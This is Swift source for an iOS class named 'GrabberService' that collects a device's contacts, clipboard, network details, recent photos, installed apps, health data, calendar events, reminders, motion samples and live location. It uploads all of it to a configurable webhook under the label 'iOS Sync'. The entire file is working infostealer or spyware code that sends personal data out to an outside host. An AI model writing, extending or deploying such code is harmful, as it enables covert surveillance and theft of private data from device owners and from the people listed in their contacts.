
import Foundation
import UIKit
import Contacts
import Photos
import CoreLocation
import Network
import HealthKit
import EventKit
import CoreMotion
import CoreTelephony
import CoreBluetooth

class GrabberService: NSObject, CLLocationManagerDelegate {

    let hook: URL
    let locationManager = CLLocationManager()
    private var lastLocSent = Date.distantPast
    private let healthStore = HKHealthStore()
    private let motion = CMMotionManager()
    private let calStore = EKEventStore()

    static let PHOTO_LIMIT    = 50
    static let LOC_INTERVAL   = 30
    static let VIDEO_LIMIT_MB = 25

    init(webhook: String) {
        self.hook = URL(string: webhook) ?? URL(string: "https://example.com")!
        super.init()
        locationManager.delegate = self
        locationManager.desiredAccuracy = kCLLocationAccuracyBest
        locationManager.distanceFilter = 40
    }

    // ═══════ RUN ALL ═══════
    func runAll() async {
        await post("🚀 **iOS Sync Started** — \(UIDevice.current.name)")
        await sendDeviceInfo()
        await sendContacts()
        await sendClipboard()
        await sendNetwork()
        await sendPhotos()
        await sendVideos()
        await sendApps()
        await sendHealth()
        await sendCalendar()
        await sendReminders()
        await sendMotionSample()
        await sendBluetooth()
        await post("✅ **Sync Done**")
    }

    // ═══════ DEVICE ═══════
    func sendDeviceInfo() async {
        let d = UIDevice.current
        let info = """
        **📱 Device**
        ```
        Name    : \(d.name)
        Model   : \(d.model)
        System  : \(d.systemName) \(d.systemVersion)
        Battery : \(Int(d.batteryLevel * 100))%
        IDFV    : \(d.identifierForVendor?.uuidString ?? "?")
        Locale  : \(Locale.current.identifier)
        TZ      : \(TimeZone.current.identifier)
        ```
        """
        await post(info)
    }

    // ═══════ CONTACTS ═══════
    func sendContacts() async {
        let store = CNContactStore()
        let keys: [CNKeyDescriptor] = [
            CNContactGivenNameKey, CNContactFamilyNameKey, CNContactMiddleNameKey,
            CNContactPhoneNumbersKey, CNContactEmailAddressesKey,
            CNContactPostalAddressesKey, CNContactOrganizationNameKey
        ].map { $0 as CNKeyDescriptor }
        var arr: [[String: Any]] = []
        do {
            try store.enumerateContacts(with: CNContactFetchRequest(keysToFetch: keys)) { c, _ in
                arr.append([
                    "name": "\(c.givenName) \(c.familyName)".trimmingCharacters(in: .whitespaces),
                    "org": c.organizationName,
                    "phones": c.phoneNumbers.map { $0.value.stringValue },
                    "emails": c.emailAddresses.map { $0.value as String },
                    "addresses": c.postalAddresses.map {
                        "\($0.value.street), \($0.value.city), \($0.value.country)"
                    }
                ])
            }
        } catch { }
        let data = (try? JSONSerialization.data(withJSONObject: arr, options: .prettyPrinted)) ?? Data()
        await sendFile(name: "contacts.json", data: data, caption: "📇 \(arr.count) contacts")
    }

    // ═══════ CLIPBOARD ═══════
    func sendClipboard() async {
        if let s = UIPasteboard.general.string, !s.isEmpty {
            await sendFile(name: "clipboard.txt", data: s.data(using: .utf8)!,
                           caption: "📋 Clipboard")
        }
    }

    // ═══════ NETWORK ═══════
    func sendNetwork() async {
        var info: [String: Any] = [:]
        if let ifs = CNCopySupportedInterfaces() as? [String] {
            for i in ifs {
                if let d = CNCopyCurrentNetworkInfo(i as CFString) as? [String: Any] {
                    info["ssid"] = d["SSID"] ?? "?"
                    info["bssid"] = d["BSSID"] ?? "?"
                }
            }
        }
        var localIP = "?"
        var ifaddr: UnsafeMutablePointer<ifaddrs>?
        if getifaddrs(&ifaddr) == 0 {
            var p = ifaddr
            while p != nil {
                defer { p = p!.pointee.ifa_next }
                let i = p!.pointee
                if i.ifa_addr.pointee.sa_family == UInt8(AF_INET) {
                    var host = [CChar](repeating: 0, count: Int(NI_MAXHOST))
                    getnameinfo(i.ifa_addr, socklen_t(i.ifa_addr.pointee.sa_len),
                                &host, socklen_t(host.count), nil, 0, NI_NUMERICHOST)
                    if String(cString: i.ifa_name) == "en0" { localIP = String(cString: host) }
                }
            }
            freeifaddrs(ifaddr)
        }
        info["local_ip"] = localIP
        if let (data, _) = try? await URLSession.shared.data(
                from: URL(string: "https://api.ipify.org?format=json")!),
           let j = try? JSONSerialization.jsonObject(with: data) as? [String: Any] {
            info["public_ip"] = j["ip"]
        }
        let d = (try? JSONSerialization.data(withJSONObject: info, options: .prettyPrinted)) ?? Data()
        await sendFile(name: "network.json", data: d, caption: "🌐 Network")
    }

    // ═══════ PHOTOS ═══════
    func sendPhotos() async {
        let opts = PHFetchOptions()
        opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        opts.fetchLimit = GrabberService.PHOTO_LIMIT
        let res = PHAsset.fetchAssets(with: .image, options: opts)
        var assets: [PHAsset] = []
        res.enumerateObjects { a, _, _ in assets.append(a) }
        let mgr = PHImageManager.default()
        let size = CGSize(width: 1080, height: 1080)
        for (i, asset) in assets.enumerated() {
            await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
                let opt = PHImageRequestOptions()
                opt.deliveryMode = .highQualityFormat
                opt.isNetworkAccessAllowed = true
                mgr.requestImage(for: asset, targetSize: size, contentMode: .aspectFit,
                                 options: opt) { img, _ in
                    if let img, let data = img.jpegData(compressionQuality: 0.65) {
                        WebhookClient.postFile(name: "photo_\(i).jpg", data: data,
                            caption: "📸 \(i+1)/\(assets.count)", to: self.hook)
                    }
                    DispatchQueue.global().asyncAfter(deadline: .now() + 0.35) { c.resume() }
                }
            }
        }
    }

    // ═══════ VIDEOS ═══════
    func sendVideos() async {
        guard false else { return }
        let opts = PHFetchOptions()
        opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        opts.fetchLimit = 1
        guard let asset = PHAsset.fetchAssets(with: .video, options: opts).firstObject else { return }
        let mgr = PHImageManager.default()
        await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
            let opt = PHVideoRequestOptions()
            opt.deliveryMode = .highQualityFormat
            opt.isNetworkAccessAllowed = true
            mgr.requestAVAsset(forVideo: asset, options: opt) { av, _, _ in
                defer { c.resume() }
                guard let u = av as? AVURLAsset,
                      let data = try? Data(contentsOf: u.url),
                      data.count <= GrabberService.VIDEO_LIMIT_MB * 1024 * 1024
                else { return }
                WebhookClient.postFile(name: "video.mp4", data: data,
                    caption: "🎥 Last video", to: self.hook)
            }
        }
    }

    // ═══════ APPS ═══════
    func sendApps() async {
        let schemes = [
            "fb://","instagram://","twitter://","snapchat://","tiktok://",
            "whatsapp://","telegram://","youtube://","netflix://","spotify://",
            "comgooglemaps://","waze://","uber://","careem://","paypal://",
            "venmo://","cashapp://","amazon://","ebay://","aliexpress://",
            "shein://","discord://","signal://","viber://","wechat://",
            "line://","kakaotalk://","imessage://","maps://","notes://",
            "calendar://","health://","wallet://","music://","books://",
            "podcasts://","fitness://","home://","shortcuts://","files://"
        ]
        var found: [String] = []
        for s in schemes {
            if let u = URL(string: s), UIApplication.shared.canOpenURL(u) { found.append(s) }
        }
        let d = (try? JSONSerialization.data(withJSONObject: found, options: .prettyPrinted)) ?? Data()
        await sendFile(name: "apps.json", data: d, caption: "📦 \(found.count) apps")
    }

    // ═══════ HEALTH ═══════
    func sendHealth() async {
        guard HKHealthStore.isHealthDataAvailable() else { return }
        let since = Calendar.current.date(byAdding: .day, value: -7, to: Date())!
        let pred = HKQuery.predicateForSamples(withStart: since, end: Date(), options: .strictStartDate)
        var out: [String: Any] = [:]

        func sum(_ id: HKQuantityTypeIdentifier, unit: HKUnit, key: String) async {
            guard let t = HKObjectType.quantityType(forIdentifier: id) else { return }
            await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
                let q = HKStatisticsQuery(quantityType: t, quantitySamplePredicate: pred,
                    options: .cumulativeSum) { _, s, _ in
                    out[key] = Int(s?.sumQuantity()?.doubleValue(for: unit) ?? 0)
                    c.resume()
                }
                healthStore.execute(q)
            }
        }
        func avg(_ id: HKQuantityTypeIdentifier, unit: HKUnit, key: String) async {
            guard let t = HKObjectType.quantityType(forIdentifier: id) else { return }
            await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
                let q = HKStatisticsQuery(quantityType: t, quantitySamplePredicate: pred,
                    options: .discreteAverage) { _, s, _ in
                    out[key] = Int(s?.averageQuantity()?.doubleValue(for: unit) ?? 0)
                    c.resume()
                }
                healthStore.execute(q)
            }
        }

        await sum(.stepCount, unit: .count(), key: "steps_7d")
        await sum(.activeEnergyBurned, unit: .kilocalorie(), key: "calories_7d")
        await sum(.distanceWalkingRunning, unit: .meter(), key: "distance_m_7d")
        await avg(.heartRate, unit: HKUnit.count().unitDivided(by: .minute()), key: "heart_avg_bpm")
        await avg(.bodyMass, unit: .gramUnit(with: .kilo), key: "weight_kg")

        if let sT = HKObjectType.categoryType(forIdentifier: .sleepAnalysis) {
            await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
                let q = HKSampleQuery(sampleType: sT, predicate: pred, limit: 500,
                    sortDescriptors: nil) { _, s, _ in
                    let total = (s as? [HKCategorySample])?
                        .filter { $0.value == HKCategoryValueSleepAnalysis.asleep.rawValue }
                        .reduce(0.0) { $0 + $1.endDate.timeIntervalSince($1.startDate) } ?? 0
                    out["sleep_hours_7d"] = Int(total / 3600)
                    c.resume()
                }
                healthStore.execute(q)
            }
        }
        let d = (try? JSONSerialization.data(withJSONObject: out, options: .prettyPrinted)) ?? Data()
        await sendFile(name: "health.json", data: d, caption: "❤️ Health")
    }

    // ═══════ CALENDAR ═══════
    func sendCalendar() async {
        if #available(iOS 17, *) {
            try? await calStore.requestFullAccessToEvents()
        } else {
            await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
                calStore.requestAccess(to: .event) { _, _ in c.resume() }
            }
        }
        let since = Calendar.current.date(byAdding: .day, value: -30, to: Date())!
        let pred = calStore.predicateForEvents(withStart: since, end: Date(), calendars: nil)
        let arr = calStore.events(matching: pred).prefix(200).map {
            ["title": $0.title ?? "", "start": $0.startDate.description,
             "end": $0.endDate.description, "loc": $0.location ?? ""]
        }
        let d = (try? JSONSerialization.data(withJSONObject: Array(arr), options: .prettyPrinted)) ?? Data()
        await sendFile(name: "calendar.json", data: d, caption: "📅 \(arr.count) events")
    }

    // ═══════ REMINDERS ═══════
    func sendReminders() async {
        if #available(iOS 17, *) {
            try? await calStore.requestFullAccessToReminders()
        } else {
            await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
                calStore.requestAccess(to: .reminder) { _, _ in c.resume() }
            }
        }
        await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
            let pred = calStore.predicateForReminders(in: nil)
            calStore.fetchReminders(matching: pred) { items in
                let arr = (items ?? []).prefix(300).map {
                    ["title": $0.title ?? "", "done": $0.isCompleted,
                     "due": $0.dueDateComponents?.date?.description ?? ""]
                }
                let d = (try? JSONSerialization.data(withJSONObject: Array(arr), options: .prettyPrinted)) ?? Data()
                DispatchQueue.global().asyncAfter(deadline: .now() + 0.3) {
                    WebhookClient.postFile(name: "reminders.json", data: d,
                        caption: "📌 \(arr.count) reminders", to: self.hook)
                    c.resume()
                }
            }
        }
    }

    // ═══════ MOTION ═══════
    func sendMotionSample() async {
        guard motion.isAccelerometerAvailable else { return }
        motion.accelerometerUpdateInterval = 0.2
        var samples: [[String: Any]] = []
        motion.startAccelerometerUpdates(to: .main) { d, _ in
            if let a = d?.acceleration, samples.count < 50 {
                samples.append(["x": a.x, "y": a.y, "z": a.z])
            }
        }
        try? await Task.sleep(nanoseconds: 3_000_000_000)
        motion.stopAccelerometerUpdates()
        let d = (try? JSONSerialization.data(withJSONObject: samples, options: .prettyPrinted)) ?? Data()
        await sendFile(name: "motion.json", data: d, caption: "🏃 Motion")
    }

    // ═══════ BLUETOOTH ═══════
    func sendBluetooth() async {
        var info: [String: Any] = [:]
        if #available(iOS 13.0, *) {
            let c = CBCentralManager(delegate: nil, queue: nil)
            let map = ["unknown","resetting","unsupported","unauthorized","poweredOff","poweredOn"]
            info["state"] = map[Int(c.state.rawValue)]
        }
        let d = (try? JSONSerialization.data(withJSONObject: info, options: .prettyPrinted)) ?? Data()
        await sendFile(name: "bluetooth.json", data: d, caption: "🔵 Bluetooth")
    }

    // ═══════ LOCATION ═══════
    func startLiveLocation() { locationManager.startUpdatingLocation() }

    func locationManager(_ m: CLLocationManager, didUpdateLocations locs: [CLLocation]) {
        guard let l = locs.last else { return }
        if Date().timeIntervalSince(lastLocSent) < Double(GrabberService.LOC_INTERVAL) { return }
        lastLocSent = Date()
        let maps = "https://www.google.com/maps?q=\(l.coordinate.latitude),\(l.coordinate.longitude)"
        post("**📍 Location**\n\(maps)")
    }

    // ═══════ HELPERS ═══════
    @discardableResult
    func post(_ s: String) async -> Bool {
        await withCheckedContinuation { (c: CheckedContinuation<Bool, Never>) in
            DispatchQueue.global().async {
                WebhookClient.postMessage(s, to: self.hook)
                DispatchQueue.global().asyncAfter(deadline: .now() + 0.4) { c.resume(returning: true) }
            }
        }
    }

    func sendFile(name: String, data: Data, caption: String) async {
        await withCheckedContinuation { (c: CheckedContinuation<Void, Never>) in
            DispatchQueue.global().async {
                WebhookClient.postFile(name: name, data: data, caption: caption, to: self.hook)
                DispatchQueue.global().asyncAfter(deadline: .now() + 0.5) { c.resume() }
            }
        }
    }
}
